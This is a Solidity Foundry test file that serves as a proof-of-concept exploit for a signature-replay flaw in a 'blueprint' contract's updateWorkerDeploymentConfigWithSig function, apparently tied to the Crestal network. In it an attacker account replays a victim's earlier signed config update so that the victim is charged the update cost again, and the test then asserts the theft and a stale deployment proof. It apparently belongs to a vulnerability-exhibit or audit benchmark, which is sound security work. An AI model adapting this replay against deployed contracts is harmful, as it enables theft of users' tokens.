// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L15_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant COST = 100e18;
    string private constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(PK);
        address bob = address(0xB0B);

        _setup(alice);
        bytes32 reqId = _createAgent(alice);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes memory sig1 = _sign(PK, "config1");
        bytes memory sig2 = _sign(PK, "config2");

        _update(alice, reqId, "config1", sig1);
        _update(alice, reqId, "config2", sig2);

        uint256 beforeBal = mockToken.balanceOf(alice);
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqId, "config1", sig1
        );
        uint256 afterBal = mockToken.balanceOf(alice);

        assertEq(beforeBal - afterBal, COST, "replay did not charge victim");

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, reqId, "stale-proof");
        assertEq(blueprint.getDeploymentProof(reqId), "stale-proof");
    }

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(alice, 1000e18);

        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address alice) private returns (bytes32 reqId) {
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _sign(uint256 pk, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _update(address who, bytes32 reqId, string memory cfg, bytes memory sig) private {
        vm.prank(who);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqId, cfg, sig
        );
    }
}
